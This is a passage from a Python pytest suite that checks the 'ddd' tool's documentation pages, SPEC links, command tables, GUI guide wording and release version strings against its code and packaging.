        row = re.search(r"\* - ``file-kind``\n(.*?)\n   \* - ``", CONSISTENCY_CHECKS, flags=re.S)
        assert row is not None
        for kind in FILE_KINDS:
            assert f"``{kind}``" in row.group(1), f"the file-kind row does not name {kind}"


CAPPED = {"docs/faq.rst": PAGES["docs/faq.rst"], "SPEC.md": SPEC}
"""The documents that state how large a shape may be, and so have to state the same numbers."""


class TestTheCapsOnAShape:
    """Four limits an object is held to, and the page that answered there were none.

    The caps arrived in 0.9.0 and the FAQ's answer did not move, so a reader sizing a buffer
    by the page met ``error[schema]`` on the day the product went past ten million - the one
    kind of documentation mistake that costs a whole day, since the page promises exactly
    the thing the tool refuses.

    Read from the analysis rather than from a list of numbers written here, so that a cap
    changed in the code fails on the pages that state it.
    """

    @pytest.mark.parametrize("document", sorted(CAPPED))
    def test_the_caps_are_stated_as_the_analysis_applies_them(self, document: str) -> None:
        text = flattened(CAPPED[document])
        for cap in (MAX_ELEMENTS, _MAX_LEAVES):
            spelled = f"{cap:,}".replace(",", " ")
            assert spelled in text, f"{document} does not state the cap of {spelled}"

    def test_the_page_that_answers_how_large_no_longer_promises_no_bound(self) -> None:
        answer = flattened(PAGES["docs/faq.rst"]).split("How large may an array be?", 1)[1]
        assert "no bound" not in answer, "the FAQ still answers that a shape is unbounded"
        assert "caps neither" not in answer, "the FAQ still answers that DDD caps nothing"
        assert "schema" in answer, "the FAQ does not say what a shape past a cap is reported as"


class TestCommands:
    @pytest.mark.parametrize("command", commands())
    def test_every_command_is_named_in_the_spec(self, command: str) -> None:
        """The developer page promises the SPEC names every command, and nothing read it.

        The test beside this one compares the parser with a list written out here, which
        catches a command appearing or disappearing and says nothing whatever about the
        specification - so the SPEC could have gone on describing thirteen commands, or
        naming one that no longer exists, without a red test.
        """
        assert f"ddd {command}" in SPEC or f"`{command}`" in SPEC

    def test_the_parser_offers_the_commands_this_suite_knows_about(self) -> None:
        """A change detector on the parser: a new command has to be added here, and the tests
        above then hold it to being named in the SPEC and to having its row in the command
        table."""
        assert set(commands()) == {
            "check",
            "compare",
            "generate",
            "list",
            "dump",
            "id",
            "schema",
            "build-info",
            "lsp",
            "gui",
            "checks",
            "cmake-dir",
            "templates-dir",
            "sources",
            "artefacts",
            "tool",
        }


def commands_with(option: str) -> list[str]:
    """The subcommands offering an option, an artefact of ``generate`` counting for it."""
    parser = _build_parser()
    action = next(
        action for action in parser._actions if isinstance(action, argparse._SubParsersAction)
    )

    def offers(sub: argparse.ArgumentParser) -> bool:
        for candidate in sub._actions:
            if option in candidate.option_strings:
                return True
            if isinstance(candidate, argparse._SubParsersAction):
                return any(offers(nested) for nested in candidate.choices.values())
        return False

    return sorted(name for name, sub in action.choices.items() if offers(sub))


class TestTheCommandPage:
    """The hand-written half of the command reference, held to the parser as the other half is."""

    COMMAND_PAGE = PAGES["docs/command_line_interface.rst"]

    @pytest.mark.parametrize("command", commands())
    def test_every_command_has_a_row_in_the_command_table(self, command: str) -> None:
        assert f"``ddd {command}" in self.COMMAND_PAGE

    def test_the_schema_kinds_are_the_ones_the_parser_offers(self) -> None:
        """A kind added to ``ddd schema`` has to reach the sentence that lists them."""
        listed = re.search(
            r"print the json schema of ((?:``[a-z]+``(?:, | or )?)+)", flattened(self.COMMAND_PAGE)
        )
        assert listed is not None
        assert set(re.findall(r"``([a-z]+)``", listed.group(1))) == set(schema_models())

    def test_the_commands_said_to_take_format_json_are_the_ones_that_do(self) -> None:
        """The command page enumerates them, and counts them in words as well."""
        expected = commands_with("--format")
        counted = re.search(
            r"(\w+) commands understand ``--format json``: ((?:``[a-z-]+``(?:, | and )?)+)",
            flattened(self.COMMAND_PAGE),
        )
        assert counted is not None, "the command page no longer says which commands take it"
        assert NUMBER_WORDS[counted.group(1).lower()] == len(expected)
        assert sorted(re.findall(r"``([a-z-]+)``", counted.group(2))) == expected


class TestTheGuideToTheValuesGrid:
    """``docs/gui.rst`` says what the values grid of ``ddd gui`` does with the numbers typed and
    pasted into it and with its cells: its section on the grid and on how a number is read.
    Each test reads the guide, whose sentences are held to ``numbers.ts``, ``objectValues.ts``,
    ``typedCells.ts`` and ``object_values.py``."""

    def test_a_table_past_about_10_000_counts_is_said_to_be_set_cell_by_cell(self) -> None:
        """Decision 3.6, as ``client.ts`` refuses such a table (3:I8), and what is refused besides
        it: every plan whose request would outgrow one address."""
        text = flattened(GUI_GUIDE)
        assert (
            "A table past about 10,000 counts is not one ``ddd gui`` takes: one whose counts "
            "outgrow the address a request carries"
        ) in text
        assert (
            "in a sentence naming the object and saying to set its values cell by cell, or in its "
            "file in an editor. Any other plan whose request would outgrow that address is refused "
            "the same way, naming its route."
        ) in text
        # ``getValuesPlan`` refuses before the address is asked for.
        assert "is refused as it is pasted, before anything is asked of the server," in text
        client = (GUI_SOURCE / "api" / "client.ts").read_text(encoding="utf-8")
        assert "// Refused before it is asked for, as `request` refuses any address too long" in (
            client
        )

    def test_the_values_grid_is_said_to_refuse_a_whole_number_past_2_53(self) -> None:
        """What ``objectValues.ts`` and ``object_values.py`` do with a number the page's double
        cannot hold, said on the guide, where the grid is described."""
        text = flattened(GUI_GUIDE)
        assert (
            "a cell of an integer datatype refuses a number past 2^53 either side of zero, however "
            "it is spelled, where it is typed or pasted in raw, and a fraction the double would "
            "drop with it; in physical it refuses a value whose raw count lies past 2^53"
        ) in text
        assert (
            "A float's cell takes every number as the double it is, but none past what its float "
            "holds, nor one rounding to zero in it"
        ) in text
        assert (
            "typed or pasted in raw into a ``float32`` cell, a number is planned as the float32 it "
            "rounds to, so C's ``3.4028235e38`` is FLT_MAX's own double"
        ) in text
        assert "or one at 2^53 in a ``uint64`` or ``sint64``, says it cannot show it" in text
        assert (
            "from the page neither takes a whole number at 2^53 or past it, as a value or as a "
            "limit, however it is written - the server refuses a bound at or past 2^53 for either, "
            "written in digits or as a float"
        ) in text
        assert (
            "show a bound past 2^53 in its file's own digits and weigh a bound by the datatype "
            "the declarations state: a float's as the double it is, refused past every double or "
            "where it rounds to zero in one, and any other's refused past 2^53 however it is "
            "spelled, and where it has a fraction the page cannot hold exactly"
        ) in text
        assert "wherever the double would send another number than the one typed" not in text

    def test_the_values_grid_is_said_to_write_numbers_as_they_are(self) -> None:
        """What ``numbers.ts`` and ``object_values.py`` write of a number typed, and what Physical
        shows, said on the guide, where the grid is described."""
        text = flattened(GUI_GUIDE)
        assert (
            "A physical value comes to its raw count exactly, worked out on the decimals typed "
            "and the conversion's own: a whole datatype's count is the nearest one, an exact half "
            "going to the even count, either side of zero, as ``round_physical`` rounds"
        ) in text
        assert (
            "a float's is the float its datatype stores nearest, spelled as briefly as it reads "
            "back, so 0.3 at a factor of 0.1 is 3"
        ) in text
        # The final wave: FLT_MAX's briefest spelling is a double past it, and a boolean is
        # written as one.
        assert (
            "FLT_MAX, either side of zero, is its own double, 3.4028234663852886e+38, planned so "
            "and shown so in raw: its briefest spelling, 3.4028235e+38, is a double past it, which "
            "the server and ``ddd check`` refuse a ``float32``"
        ) in text
        assert (
            "A float's value is written as a float, its whole numbers too, and a boolean's as "
            "``true`` or ``false``"
        ) in text
        # Fix round 1, M7 and M4: the shortest decimal is a float's; a whole datatype shows the
        # exact product, and a float32 reads as the float32 its file's number rounds to.
        old = "Physical shows the shortest decimal that reads back as the raw count it shows"
        assert old not in text
        assert (
            "Physical shows a whole datatype's raw count as the exact product, the count times the "
            "factor plus the offset, and a float's as the shortest decimal whose plan comes to "
            "that same float"
        ) in text
        assert (
            "a ``float32``'s being the float32 its file's number rounds to, which raw shows the "
            "same way, so a ``float32`` its file spells ``0.10000000149011612`` reads 0.1"
        ) in text
        assert (
            "never cut at twelve significant digits and never with the tail of the double "
            "arithmetic: 255 counts of 0.03 read 7.65"
        ) in text

    def test_the_values_grid_is_said_to_read_numbers_by_one_grammar(self) -> None:
        """What ``numbers.ts`` reads a number by, in every field, said where the grid is
        described: decimal notation, the spellings refused, and the one rule for a comma."""
        text = flattened(GUI_GUIDE)
        assert (
            "Every field of the page reads a number the same way, in decimal notation: an "
            "optional sign, digits with an optional fraction or a fraction alone, and an optional "
            "exponent, the white space around it ignored"
        ) in text
        assert (
            "A number written in hexadecimal, binary or octal, ``Infinity``, ``NaN`` and digits "
            "parted by underscores are refused in one sentence, the same in every field, and "
            "nothing is asked of the server for them - but a size and a dimension, which may name "
            "a constant, read ``Infinity`` and ``NaN`` as names, as they read any name"
        ) in text
        # Fix round 1, M7: a first group of more than three digits named; M1: values read
        # together decided by commas grouping thousands as by a decimal comma, a block showing both
        # refused, the choice asked only where nothing else decides, and an answer standing; M7:
        # every field offering no choice named, not a range's alone.
        assert "after a first group of 0, or before anything but exactly three digits" not in text
        assert (
            "A comma is a decimal point where it cannot group thousands - after a first group of 0 "
            "or of more than three digits, or before anything but exactly three digits - and "
            "groups thousands where it cannot be a decimal point, two of them or a point after it; "
            "text holding both has its decimal point last, so ``1.234,5`` and ``1,234.5`` both "
            "read 1234.5"
        ) in text
        assert (
            "A block pasted where one value's comma can only be a decimal point reads every comma "
            "of it as one"
        ) not in text
        assert (
            "Values read together - a block pasted, the cells typed into a grid, a range's two "
            "fields - read a comma that could be either as the others show theirs, where they all "
            "show one reading: ``0,5`` makes ``1,250`` beside it one and a quarter, and "
            "``1,234,567`` makes ``1,500`` beside it fifteen hundred"
        ) in text
        assert (
            "A block pasted whose values show both readings is refused, in a sentence saying what "
            "it mixes"
        ) in text
        assert (
            "A comma that could be either, ``1,200``, is refused with the choice of what it means "
            "one press away where nothing else decides it, the same for a cell typed into and for "
            "a block pasted, and an answer given stands"
        ) in text
        assert "a range's two fields offer no such choice" not in text
        assert (
            "Only the grid offers that choice: a range's two fields, a size, a dimension, a "
            "constant's value, a section's alignment and a raster's event refuse such a comma in "
            "the same sentence"
        ) in text
        assert "A boolean takes 0 and 1 alone, in physical as in raw" in text

    def test_the_values_grid_is_said_to_draw_its_shape_and_its_hollow_cells(self) -> None:
        """What ``objectValues.ts`` draws of a grid's columns and of a cell the file does not
        state, and what the plan routes answer for a change of nothing, said where the grid is
        described."""
        text = flattened(GUI_GUIDE)
        assert (
            "The grid has a column for each its shape has, and a row for each: a breakpoint only "
            "labels its column"
        ) in text
        assert (
            "A cell the file does not state - past the end of a short ``init``, or any cell of a "
            "declaration stating none - is drawn hollow, empty under a dashed border, its name "
            "saying it is not stated"
        ) in text
        assert (
            "A plan whose edit would leave its file as it was, every byte the same - a table "
            "pasted over the values the file spells, a description typed as it stands - is no "
            "change, and is offered as none"
        ) in text

    def test_the_values_picture_is_said_to_draw_what_the_file_states(self) -> None:
        """What ``ValuesGridView.tsx`` draws under the grid (``plotDrawn``, ``valuePlot.ts``), said
        where the grid is described: the values the file states, placed by index where the axis
        states fewer breakpoints than the shape, and no picture of a grid stating nothing."""
        text = flattened(GUI_GUIDE)
        assert "left undrawn only where there is no grid to begin with" not in text
        assert (
            "or over plain indices where it has no axis, or one stating fewer breakpoints than "
            "the shape has columns, its ticks then reading the indices too, and no axis named "
            "under them"
        ) in text
        assert (
            "It draws what the file states, as the cells do: a scalar's one value draws none, "
            "and nor does a grid whose file states nothing, every cell of it hollow"
        ) in text

    def test_the_values_grid_is_said_to_hold_the_cells_typed_as_one_change(self) -> None:
        """What ``ValuesPage.tsx`` and ``typedCells.ts`` do with cells typed one after another,
        said on the guide, where the grid is described: held together, one change, one Apply and
        one undo."""
        text = flattened(GUI_GUIDE)
        assert "One cell is changed at a time" not in text
        assert (
            "Cells typed into are held together, each showing what was typed into it, and "
            "previewed as one change"
        ) in text
        assert "that one Apply writes, like every other change here, and one undo puts back" in text
        # The final wave: the sentence names five elements, then how many more, and the whole init
        # is written where the file does not write the array out far enough for the cells typed.
        assert "in a sentence naming what each sets" not in text
        assert (
            "in a sentence naming how many elements it sets, the first five of them and what each "
            "is set to, then how many more, and the producing file it lands in"
        ) in text
        assert "Only the cells typed are written" not in text
        assert (
            "Each cell typed is written where it stands, the rest of the file staying as it was, "
            "its spellings and its layout too, where the file writes its ``init`` out far enough "
            "to hold them"
        ) in text
        assert (
            "where it states one value for every cell, states none, or writes too short an array, "
            "the whole ``init`` is written instead - the cells typed set in it, every other "
            "holding the value the file states for it, or zero - and the preview shows it"
        ) in text
        assert "A cell keeps the reading it was typed in" in text
        assert (
            "A cell typed back to its file's value - a ``float32``'s to the same float32 - drops "
            "out of the change"
        ) in text
        assert (
            "a cell the page refuses holds Apply back for them all, named in the sentence"
        ) in text
        assert "The sentence and Apply stay at the foot of the window" in text
        assert (
            "in place of any cells typed before it, as a cell typed after it takes the table's "
            "place"
        ) in text

    def test_a_header_pasted_is_said_to_be_taken_for_one_and_not_written(self) -> None:
        """What ``objectValues.ts``'s ``pasted`` and ``pasteSentence`` do with a table of the size a
        header makes (decision 15.1), said on the guide, where the grid is described: its first
        row and column are left out unread, and the preview's sentence says so."""
        text = flattened(GUI_GUIDE)
        assert "caught only by that preview" not in text
        assert (
            "Its header is discarded unread, and the preview's sentence says that the first row "
            "and column pasted are taken for a header and not written: a table of that size is "
            "read so whatever it holds"
        ) in text
        assert (
            "one whose header names a different axis is caught by that preview, not by the paste "
            "itself"
        ) in text

    def test_one_value_pasted_into_a_cell_is_said_to_set_it(self) -> None:
        """What ``objectValues.ts``'s ``pastedValue`` and the grid's cells do with one value pasted
        (decision 15.2), said on the guide, where the grid is described: it sets the cell it is
        pasted into as a cell typed, a scalar's one cell included, anything more is a table, and a
        paste of no text at all changes nothing (``nothingPasted``)."""
        text = flattened(GUI_GUIDE)
        assert "nothing is drawn of one point, nor pasted into it" not in text
        assert "nothing is drawn of one point, nor a table pasted into it" in text
        assert (
            "One value pasted into a cell - a single cell of text, a trailing line break aside - "
            "is no table: it sets that cell as if typed into it, held with the cells typed before "
            "it; anything more, pasted into a cell or anywhere else in the grid, is a table"
        ) in text
        assert (
            "A paste of no text at all - nothing, or an image alone - changes nothing: the cell it "
            "is pasted into keeps what was typed there, as any text field keeps its text."
        ) in text


def generate_options(artefact: str) -> set[str]:
    """The long options ``ddd generate ARTEFACT`` takes."""
    parser = _build_parser()
    commands = next(
        action for action in parser._actions if isinstance(action, argparse._SubParsersAction)
    )
    artefacts = next(
        action
        for action in commands.choices["generate"]._actions
        if isinstance(action, argparse._SubParsersAction)
    )
    return {
        option
        for action in artefacts.choices[artefact]._actions
        for option in action.option_strings
        if option.startswith("--")
    }


class TestWhatAnEditMayPost:
    """``POST /api/edit``'s own limit, said on the developer page beside the benchmark's bodies it
    is sized above, as the server holds it (15:I4)."""

    def test_the_developer_page_says_the_chain_shapes_body_and_the_limit_holding_it(self) -> None:
        text = flattened(PAGES["docs/developer_documentation.rst"])
        assert (
            "The ``chain`` shape's, which these runs leave out, is 4,213,186 bytes at 100,000 "
            "declarations clean and 4,706,936 findings-heavy"
        ) in text
        assert (
            "The most the generator makes at any density of findings is the chain shape's at "
            "``--unread 0.625`` or ``0.875``, 4,725,352 bytes"
        ) in text
        assert (
            f"Each is held, as the runs' bodies are, by the {EDIT_BODY:,} bytes ``POST /api/edit`` "
            "takes"
        ) in text


class TestTheA2lOptions:
    """The options the a2l takes and the c does not say where its addresses and its byte order
    come from, and what the project pastes into its module, so every document that says how to
    run ``generate`` names each of them."""

    OWN = sorted(generate_options("a2l") - generate_options("c"))

    def test_they_are_the_sources_of_the_addresses_the_byte_order_and_the_module_fragment(
        self,
    ) -> None:
        """The positive control: what the test below is parametrized over is not nothing."""
        assert self.OWN == ["--a2l-module-fragment", "--address-map", "--byte-order", "--image"]

    @pytest.mark.parametrize("option", OWN)
    @pytest.mark.parametrize(
        ("document", "spelling"),
        [
            ("docs/command_line_interface.rst", "``{}``"),
            ("SPEC.md", "`{}"),
        ],
    )
    def test_every_one_is_named(self, option: str, document: str, spelling: str) -> None:
        text = SPEC if document == "SPEC.md" else PAGES[document]
        assert spelling.format(option) in text


class TestTheDocumentationSite:
    """The site serves every version under its own directory, so a link without one is a 404.

    The root redirects to the newest release; ``latest/`` follows master, which is this tree,
    so a page a link names under it has to exist here.
    """

    @pytest.mark.parametrize("page", sorted(PAGES))
    def test_every_link_into_the_site_names_a_version_and_a_page(self, page: str) -> None:
        for link in re.findall(r"https://sauci\.github\.io/ddd/([^\s)>`\"]*)", PAGES[page]):
            if not link:
                continue  # the root, which redirects to the newest release
            version, _, path = link.partition("/")
            assert version == "latest" or re.fullmatch(r"v\d+(?:\.\d+)*", version), (
                f"{page} links {link}, which the site does not serve: pages live under "
                f"latest/ or v<tag>/"
            )
            if version == "latest" and path:
                target = ROOT / "docs" / path.split("#", 1)[0].replace(".html", ".rst")
                assert target.is_file(), f"{page} links {link}, and {target.name} does not exist"

    def test_the_build_configuration_counts_the_models_the_pages_render(self) -> None:
        """``docs/conf.py`` explains a setting by how many models the repetition would hit."""
        conf = (ROOT / "docs" / "conf.py").read_text(encoding="utf-8")
        rendered = sum(page.count("autopydantic_model::") for page in PAGES.values())
        counted = re.search(r"repeated under all ([a-z-]+) models", conf)
        assert counted is not None, "the comment no longer counts the models"
        assert spelled_number(counted.group(1)) == rendered, (
            f"docs/conf.py counts {counted.group(1)} models; the pages render {rendered}"
        )

    def test_the_acronyms_are_in_the_order_a_reader_looks_them_up_in(self) -> None:
        """The first table is alphabetical, and a term inserted anywhere else is unfindable.

        Seventeen terms the pages use were missing from it at once, which is how a page-sized
        table grows: each is added where the writer happened to be reading.
        """
        acronyms = PAGES["docs/acronyms.rst"].split("a2l keywords", 1)[0]
        terms = re.findall(r"^   \* - (.+)$", acronyms, flags=re.MULTILINE)[1:]
        assert terms == sorted(terms, key=str.lower), f"the acronyms table is out of order: {terms}"


def table_rows(page: str, heading: str) -> dict[str, str]:
    """The rows of the key table under a heading, as key to default cell.

    The reference pages write their key tables as list tables whose first cell is the key in
    double backticks and whose second is what it defaults to; the section runs from the
    heading to the next underlined title.
    """
    section = PAGES[page].split(heading, 1)[1]
    section = re.split(r"\n[^\n]+\n[-~=]{4,}\n", section, maxsplit=1)[0]
    return dict(re.findall(r"   \* - ``([a-z0-9_]+)``\n     - (.+)\n", section))


class TestTheKeyTables:
    """A key table that claims to list every key is held to the model that owns them.

    ``id`` and ``raster`` reached the definitions and the component over two releases and
    reached none of the tables, which tell a reader that an unknown key is refused.
    """

    @pytest.mark.parametrize("key", sorted(DataObject.model_fields))
    def test_every_common_key_of_a_definition_has_a_row(self, key: str) -> None:
        rows = table_rows("docs/file_formats/variable_definition.rst", "The common attributes\n")
        assert key in rows, f"the common attributes table lists {sorted(rows)}"

    @pytest.mark.parametrize("key", sorted(Component.model_fields))
    def test_every_key_of_a_component_has_a_row(self, key: str) -> None:
        rows = table_rows("docs/file_formats/component.rst", "Component description\n")
        assert key in rows, f"the component table lists {sorted(rows)}"

    @pytest.mark.parametrize("key", sorted(ScalarType.model_fields))
    def test_a_scalar_type_key_is_shown_as_required_when_the_model_requires_it(
        self, key: str
    ) -> None:
        """A cell saying "identity" where the model says required costs a whole project load."""
        rows = table_rows("docs/file_formats/types.rst", "Scalar types\n")
        assert key in rows, f"the scalar type table lists {sorted(rows)}"
        if key != "type" and ScalarType.model_fields[key].is_required():
            assert rows[key] == "required", f"{key} is required, the table says {rows[key]!r}"


class TestConcepts:
    @pytest.mark.parametrize("kind", sorted(ObjectKind))
    def test_every_object_kind_is_documented(self, kind: ObjectKind) -> None:
        assert f"`{kind.value}`" in SPEC

    @pytest.mark.parametrize("datatype", sorted(Datatype))
    def test_every_datatype_is_documented(self, datatype: Datatype) -> None:
        assert f"`{datatype.value}`" in SPEC

    def test_the_readme_points_at_files_that_exist(self) -> None:
        """A dead link in the README is a lie about where the code lives."""
        for kind, target in re.findall(
            r"\]\(https://github\.com/Sauci/ddd/(blob|tree)/master/([^)#]+)", README
        ):
            path = ROOT / target
            assert path.exists(), f"README links to a missing path: {target}"
            assert path.is_dir() == (kind == "tree"), (
                f"README links {target} as a {kind}; GitHub serves a directory under tree/ "
                f"and a file under blob/"
            )

    def test_the_readme_links_only_pages_the_documentation_has(self) -> None:
        """A link from the README into the site names a page that is built from ``docs/``:
        ``<page>.html`` is ``docs/<page>.rst``, and a folder's ``index.html`` is its
        ``index.rst``."""
        pages = re.findall(r"\]\(" + re.escape(DOCS_URL) + r"latest/([^)#]+)", README)
        assert pages, "the README links no page of the documentation, so this weighs nothing"
        for page in pages:
            assert page.endswith(".html"), f"the README links {page}, which is no page"
            source = ROOT / "docs" / (page.removesuffix(".html") + ".rst")
            assert source.is_file(), f"the README links {page}, and {source} does not exist"

    def test_the_readme_links_no_path_a_reader_of_the_package_index_cannot_follow(self) -> None:
        """The README is the package description (``pyproject.toml``: ``readme``).

        PyPI renders it with the relative links exactly as written, and there is no repository
        around them there: every one of the thirty-odd links to a file of this repository was
        a 404 for anybody who arrived through the index rather than through GitHub. They are
        written absolute, the way the logo already was, which also survives the README being
        quoted anywhere else.
        """
        relative = re.findall(r"\]\((?!https?:|#)([^)]+)\)", README)
        assert not relative, (
            f"the README links these paths relatively: {relative}. The package index renders "
            f"them as written, where nothing resolves them - write "
            f"https://github.com/Sauci/ddd/blob/master/<path> instead."
        )

    def test_the_spec_points_at_files_that_exist(self) -> None:
        for target in re.findall(r"\]\((?!https?:)([^)#]+)", SPEC):
            assert (ROOT / target).exists(), f"SPEC links to a missing path: {target}"


def spec_headings() -> list[tuple[int, str]]:
    """Every markdown heading of the SPEC with its level, code blocks excluded."""
    headings = []
    fenced = False
    for line in SPEC.splitlines():
        if line.startswith("```"):
            fenced = not fenced
        elif not fenced and (found := re.match(r"(#{1,5}) (.+)", line)):
            headings.append((len(found.group(1)), found.group(2)))
    return headings


def anchor_of(heading: str) -> str:
    """The anchor GitHub derives from a heading, which is what every SPEC link targets.

    Lower case, emphasis markers dropped, punctuation removed, spaces turned into
    hyphens - the slug of the *rendered* text. Pinned by examples in the tests below,
    because every internal link of the SPEC silently stops working if this drifts from
    what GitHub actually does.
    """
    text = heading.replace("*", "").lower()
    return re.sub(r"\s", "-", re.sub(r"[^\w\s-]", "", text))


def spec_links() -> list[tuple[str, str]]:
    """Every internal link of the SPEC, as (visible text, anchor)."""
    return re.findall(r"\[([^\]]+)\]\(#([A-Za-z0-9-]+)\)", SPEC)


def spec_toc() -> list[tuple[str, str]]:
    """The entries of the table of contents, in order, as (visible text, anchor)."""
    top = SPEC.split("\n## ", 1)[0]
    return re.findall(r"^\s*[*-] \[([^\]]+)\]\(#([a-z0-9-]+)\)$", top, flags=re.MULTILINE)


class TestSpecCrossReferences:
    """The SPEC's section links and its table of contents, kept honest mechanically.

    The anchors are derived from heading text, so a retitled or renumbered section breaks
    every link to it without any renderer saying so; and the table of contents is a second
    copy of the outline, which is to say a second thing that can quietly disagree with the
    first. Neither failure shows up in a rendered preview, which is why both are pinned
    here.
    """

    @pytest.mark.parametrize(
        ("heading", "anchor"),
        [
            ("3.3.1 One object, several declarations", "331-one-object-several-declarations"),
            ("3.5 Memory placement *(planned)*", "35-memory-placement-planned"),
            ("5.2 A2L", "52-a2l"),
            ("1.1 Requirement words", "11-requirement-words"),
        ],
    )
    def test_the_anchor_rule_is_the_one_github_applies(self, heading: str, anchor: str) -> None:
        assert anchor_of(heading) == anchor

    def test_every_link_resolves_to_a_heading(self) -> None:
        """A broken anchor renders exactly like a working one; only a click tells them apart."""
        anchors = {anchor_of(text) for _, text in spec_headings()}
        dangling = [(text, target) for text, target in spec_links() if target not in anchors]
        assert not dangling, f"SPEC links that resolve to no heading: {dangling}"

    def test_the_table_of_contents_is_the_outline(self) -> None:
        """Every heading, in order, both directions: nothing missing, nothing stale.

        The list is maintained with the editor's table-of-contents generator, which starts
        at the document title and descends to the deepest level; this pins that whatever
        regenerates it keeps covering all of them.
        """
        outline = [(text, anchor_of(text)) for _, text in spec_headings()]
        assert spec_toc() == outline, (
            "the table of contents and the headings have come apart; regenerate the list at "
            "the top of SPEC.md from the section headings"
        )

    def test_a_numbered_link_points_at_the_section_it_names(self) -> None:
        """``[section 3.6](#36-...)`` states the number twice; renumbering can break the
        two apart, and the link then reads right while landing wrong."""
        for text, target in spec_links():
            numbered = re.match(r"(?:section )?(\d+(?:\.\d+)*)(?: |$)", text)
            if numbered:
                digits = numbered.group(1).replace(".", "")
                assert target.startswith(f"{digits}-"), (
                    f"the link [{text}] points at #{target}, "
                    f"which is not section {numbered.group(1)}"
                )


def paths_under_root(source: str) -> set[str]:
    """Every ``ROOT / "a" / "b"`` a module spells out, relative to the checkout.

    Only the whole chain is taken and not the directories on the way to it, and only chains
    whose parts are all literal - one assembled out of a variable is one this cannot follow.
    A ``glob`` or ``rglob`` read collapses to the directory it walks by itself, that
    directory being the receiver of the call and so the chain the walk finds.
    """
    found: set[str] = set()

    def parts(node: ast.AST) -> list[str] | None:
        if isinstance(node, ast.Name) and node.id == "ROOT":
            return []
        if not isinstance(node, ast.BinOp) or not isinstance(node.op, ast.Div):
            return None
        left = parts(node.left)
        if left is None or not isinstance(node.right, ast.Constant):
            return None
        return None if not isinstance(node.right.value, str) else [*left, node.right.value]

    def walk(node: ast.AST) -> None:
        spelled = parts(node)
        if spelled:
            found.add("/".join(spelled))
            return
        for child in ast.iter_child_nodes(node):
            walk(child)

    walk(ast.parse(source))
    return found


def images_the_docs_build_reads() -> list[str]:
    """The logo and the favicon ``docs/conf.py`` names, relative to the checkout.

    Both are spelled relative to ``docs/``, and both are read by the build rather than by a
    page, so no page names them and nothing else here would notice their absence.
    """
    tree = ast.parse((ROOT / "docs" / "conf.py").read_text(encoding="utf-8"))
    named = [
        node.value.value
        for node in ast.walk(tree)
        if isinstance(node, ast.Assign)
        and isinstance(node.value, ast.Constant)
        and isinstance(node.value.value, str)
        and any(
            isinstance(target, ast.Name) and target.id in ("html_logo", "html_favicon")
            for target in node.targets
        )
    ]
    return [(ROOT / "docs" / name).resolve().relative_to(ROOT).as_posix() for name in named]


class TestPackaging:
    """What a customer receives has to match what the sources say it is."""

    def test_the_version_is_the_same_in_both_places(self) -> None:
        """The banner of every generated file carries it, and the release tag is checked
        against it, so a drift between the package and the module is a released lie."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        assert metadata["project"]["version"] == __version__

    def test_the_editor_extension_carries_the_same_version(self) -> None:
        """The extension is a launcher for a server this package ships, so a version of its
        own would be a second number to explain, and the one a user quotes in a bug report."""
        manifest = json.loads(
            (ROOT / "editors" / "vscode" / "package.json").read_text(encoding="utf-8")
        )
        assert manifest["version"] == __version__

    def test_the_lock_file_carries_it_too(self) -> None:
        """Nothing else compares the lock's own version with anything.

        ``npm ci`` refuses a lock file out of step with its manifest's *dependencies*; the
        root package's ``version`` is not part of that comparison, and the lock records it
        twice - in its header and in the entry for the root package. So a release commit that
        bumped ``package.json`` and left the lock behind packaged a ``.vsix`` whose lock file
        said the version before, with a green extension job.
        """
        lock = json.loads(
            (ROOT / "editors" / "vscode" / "package-lock.json").read_text(encoding="utf-8")
        )
        assert lock["version"] == __version__, "the lock file's header is a version behind"
        assert lock["packages"][""]["version"] == __version__, (
            "the lock file's entry for the root package is a version behind"
        )

    def test_the_cmake_module_states_this_release(self) -> None:
        """The module refuses a ``ddd`` of another release, so it has to know its own.

        It is shipped inside the wheel and invited into a project's own tree by ``ddd
        cmake-dir``, where it then sits beside whichever tool the environment has; the
        handshake at include time compares this string with what ``ddd --version`` prints, so
        a release that bumps the package and not the module refuses *itself*.
        """
        module = (ROOT / "cmake" / "Ddd.cmake").read_text(encoding="utf-8")
        stated = re.search(r'set\(DDD_MODULE_VERSION "([^"]+)"\)', module)
        assert stated is not None, "the module no longer states which release it belongs to"
        assert stated.group(1) == __version__, (
            "cmake/Ddd.cmake states another release than the package, so every build "
            "configured with this tool is refused by its own module"
        )

    def test_the_declared_license_file_exists(self) -> None:
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        license_file = metadata["project"]["license"]["file"]
        assert (ROOT / license_file).is_file(), "the declared license file is not in the tree"

    def test_the_extension_is_installed_from_where_the_documentation_says(self) -> None:
        """The ``.vsix`` on the release is the only way in, so every page has to say so.

        The extension was never published to the Visual Studio Marketplace: the step that
        would have done it failed on both releases that ran it, and the publisher it needs
        lives in an Azure DevOps organisation nobody set up. Four pages nonetheless told a
        customer to search the Extensions view and linked an item page that answers 404.
        The release asset is what actually exists, and it is what they now name.
        """
        manifest = json.loads(
            (ROOT / "editors" / "vscode" / "package.json").read_text(encoding="utf-8")
        )
        # The item page, derived the way the marketplace addresses an extension. The *manage*
        # url is a different thing and stays: the developer documentation cites it as the
        # prerequisite of publishing there, which is guidance for a maintainer rather than an
        # install instruction pointed at a customer.
        item = f"items?itemName={manifest['publisher']}.{manifest['name']}"
        pages = [
            ROOT / "editors" / "vscode" / "README.md",
            ROOT / "docs" / "editor_integration.rst",
            ROOT / "docs" / "developer_documentation.rst",
        ]
        for page in pages:
            text = page.read_text(encoding="utf-8")
            assert item not in text, (
                f"{page.name} still sends a customer to the marketplace item page, which "
                f"has no extension on it and no workflow putting one there"
            )
            assert "ddd-<version>.vsix" in text, (
                f"{page.name} does not name the .vsix on the release, which is the only "
                f"way the extension can be installed"
            )

    def test_a_release_does_not_publish_the_extension_to_the_marketplace(self) -> None:
        """The decision, pinned where re-adding it would have to argue with something.

        The step existed, needed a ``VSCE_PAT`` nobody had, and failed on every release it
        ran on while the rest of the pipeline reported success around it. Restoring it means
        creating the publisher first - and, before that, putting the three pages above back.
        """
        assert "vsce" not in PUBLISH_WORKFLOW, (
            "the release publishes the extension to the marketplace again, but nothing "
            "installs it from there and no page tells anybody to"
        )
        assert "VSCE_PAT" not in PUBLISH_WORKFLOW, (
            "the marketplace token is back in the workflow with nothing to authenticate"
        )

    def test_the_release_carries_the_built_extension(self) -> None:
